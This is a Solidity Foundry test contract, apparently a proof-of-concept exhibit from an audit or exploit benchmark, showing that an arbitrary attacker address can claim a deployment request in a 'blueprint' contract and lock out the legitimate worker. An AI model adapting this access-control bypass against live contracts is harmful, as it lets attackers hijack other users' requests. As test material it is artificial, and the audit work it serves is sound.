// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_149_L00_r1 is ExhibitHarness {
    address constant WORKER = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);
    address constant USER = address(0xCAFE);
    address constant ATTACKER = address(0xBEEF);

    string constant SERVER = "https://example.com";
    string constant PROPOSAL = "eyJ0eXBlIjoiREEiLCJsYXRlbmN5Ijo1LCJtYXhfdGhyb3VnaHB1dCI6MjB9";

    function _createRequest(bytes32 pid) private returns (bytes32 req) {
        vm.prank(USER);
        req = blueprint.createProjectIDAndDeploymentRequest(pid, PROPOSAL, SERVER);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        vm.prank(WORKER);
        blueprint.setWorkerPublicKey(hex"010203");

        bytes32 pid1 = bytes32(uint256(0x1234));
        bytes32 req1 = _createRequest(pid1);

        vm.prank(WORKER);
        bool okBefore = _probe(
            "legitWorkerClaims",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid1, req1)
        );
        assertTrue(okBefore, "legit worker could not claim before attack");

        bytes32 pid2 = bytes32(uint256(0x5678));
        bytes32 req2 = _createRequest(pid2);

        vm.prank(ATTACKER);
        bool attackerOk = blueprint.submitDeploymentRequest(pid2, req2);
        assertTrue(attackerOk, "attacker could not claim request");

        vm.prank(WORKER);
        bool okAfter = _probe(
            "legitWorkerClaims",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, req2)
        );
        assertFalse(okAfter, "legit worker still able to claim after attacker");
    }
}
